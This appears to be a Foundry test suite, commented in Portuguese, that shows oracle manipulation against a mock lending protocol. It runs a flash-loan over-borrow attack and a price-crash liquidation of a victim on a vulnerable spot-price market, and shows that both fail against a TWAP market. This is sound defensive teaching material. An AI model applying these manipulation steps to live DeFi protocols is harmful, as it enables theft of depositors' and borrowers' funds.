// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {console2} from "forge-std/Test.sol";
import {ProtocolFixture} from "./Fixture.sol";
import {SimpleFlashLender} from "../../src/mocks/SimpleFlashLender.sol";
import {MiniLend} from "../../src/protocol/MiniLend.sol";
import {SpotPriceSource, TwapPriceSource} from "../../src/protocol/PriceSources.sol";
import {MiniLendOracleAttacker, IRouterLike, ILendLike} from "../../src/exploits/MiniLendOracleAttacker.sol";

/// @notice Manipulação de preço contra o MiniLend: preço spot (vulnerável) vs TWAP (corrigido).
///         Roda com: forge test --match-contract MiniLendOracleTest -vvvv
contract MiniLendOracleTest is ProtocolFixture {
    MiniLend lendSpot; // VULNERAVEL: preco spot + close factor 100%
    MiniLend lendTwap; // CORRIGIDO : TWAP + close factor 50%
    SimpleFlashLender flash;

    address supplier = makeAddr("supplier");
    address victim = makeAddr("victim");
    address eve = makeAddr("eve");

    function setUp() public {
        setUpProtocol();
        lendSpot = new MiniLend(tokenB, tokenA, new SpotPriceSource(pair, address(tokenB)), 10_000);
        lendTwap = new MiniLend(tokenB, tokenA, new TwapPriceSource(pair, address(tokenB), 5 minutes), 5_000);

        // provedores colocam 300.000 de tokenA em cada mercado
        tokenA.mint(supplier, 600_000e18);
        vm.startPrank(supplier);
        tokenA.approve(address(lendSpot), type(uint256).max);
        tokenA.approve(address(lendTwap), type(uint256).max);
        lendSpot.supply(300_000e18);
        lendTwap.supply(300_000e18);
        vm.stopPrank();

        flash = new SimpleFlashLender(tokenA, 0);
        tokenA.mint(address(flash), 500_000e18);

        vm.warp(block.timestamp + 1 hours); // historico de preco para o TWAP
    }

    // ----------------------------------------------------- flash loan + over-borrow

    function test_FlashLoanOverBorrowDrainsSpotMarket() public {
        MiniLendOracleAttacker atk = new MiniLendOracleAttacker(
            tokenA, tokenB, IRouterLike(address(routerVuln)), flash, ILendLike(address(lendSpot)), eve
        );
        uint256 cashBefore = lendSpot.cash();

        vm.prank(eve);
        atk.attack(100_000e18);

        console2.log("Lucro do atacante (A):", tokenA.balanceOf(eve));
        console2.log("Caixa do mercado antes/depois:", cashBefore, lendSpot.cash());
        assertGt(tokenA.balanceOf(eve), 40_000e18, "lucro sem capital proprio");
        assertLt(lendSpot.cash(), cashBefore - 40_000e18, "mercado ficou com divida podre");
    }

    function test_FlashLoanOverBorrowFailsAgainstTwapMarket() public {
        MiniLendOracleAttacker atk = new MiniLendOracleAttacker(
            tokenA, tokenB, IRouterLike(address(routerVuln)), flash, ILendLike(address(lendTwap)), eve
        );
        uint256 cashBefore = lendTwap.cash();

        vm.prank(eve);
        vm.expectRevert(bytes("sem fundos para quitar o flash loan"));
        atk.attack(100_000e18);

        assertEq(tokenA.balanceOf(eve), 0);
        assertEq(lendTwap.cash(), cashBefore, "mercado intacto");
    }

    // ----------------------------------------------------- liquidacao abusiva

    function _openVictimPosition(MiniLend lend) internal {
        tokenB.mint(victim, 10_000e18);
        vm.startPrank(victim);
        tokenB.approve(address(lend), type(uint256).max);
        lend.depositCollateral(10_000e18);
        lend.borrow(7_000e18); // 70% do colateral (limite 75%): posicao saudavel
        vm.stopPrank();
        assertFalse(lend.isLiquidatable(victim), "comeca saudavel");
    }

    /// @dev O atacante derruba o preço do colateral vendendo muito tokenB na pool.
    function _crashCollateralPrice() internal {
        fund(eve, 0, 100_000e18);
        vm.prank(eve);
        routerVuln.swapExactTokensForTokens(100_000e18, 0, address(tokenB), address(tokenA), eve, block.timestamp);
    }

    function test_LiquidationAbuseOnSpotMarket() public {
        _openVictimPosition(lendSpot);
        _crashCollateralPrice();
        assertTrue(lendSpot.isLiquidatable(victim), "o preco spot manipulado tornou a posicao liquidavel");

        vm.startPrank(eve);
        tokenA.approve(address(lendSpot), type(uint256).max);
        uint256 seized = lendSpot.liquidate(victim, 7_000e18);
        vm.stopPrank();

        console2.log("Colateral tomado (B):", seized);
        assertEq(seized, 10_000e18, "levou todo o colateral da vitima");
        assertEq(lendSpot.debtOf(victim), 0);
    }

    function test_LiquidationAbuseFailsOnTwapMarket() public {
        _openVictimPosition(lendTwap);
        _crashCollateralPrice();
        assertFalse(lendTwap.isLiquidatable(victim), "o TWAP nao se moveu: a posicao segue saudavel");

        vm.startPrank(eve);
        tokenA.approve(address(lendTwap), type(uint256).max);
        vm.expectRevert(bytes("posicao saudavel"));
        lendTwap.liquidate(victim, 7_000e18);
        vm.stopPrank();
    }

    // ----------------------------------------------------- fuzz de solvencia

    /// @dev Fuzz: nenhum empréstimo bem-sucedido deixa a dívida acima de 75% do colateral.
    function testFuzz_BorrowNeverExceedsLtv(uint256 collateral, uint256 amount) public {
        collateral = bound(collateral, 1e18, 50_000e18);
        amount = bound(amount, 1, 200_000e18);
        tokenB.mint(victim, collateral);
        vm.startPrank(victim);
        tokenB.approve(address(lendTwap), type(uint256).max);
        lendTwap.depositCollateral(collateral);
        try lendTwap.borrow(amount) {
            assertLe(lendTwap.debtOf(victim) * 10_000, lendTwap.collateralValue(victim) * 7_500 + 1e4);
        } catch {}
        vm.stopPrank();
    }
}
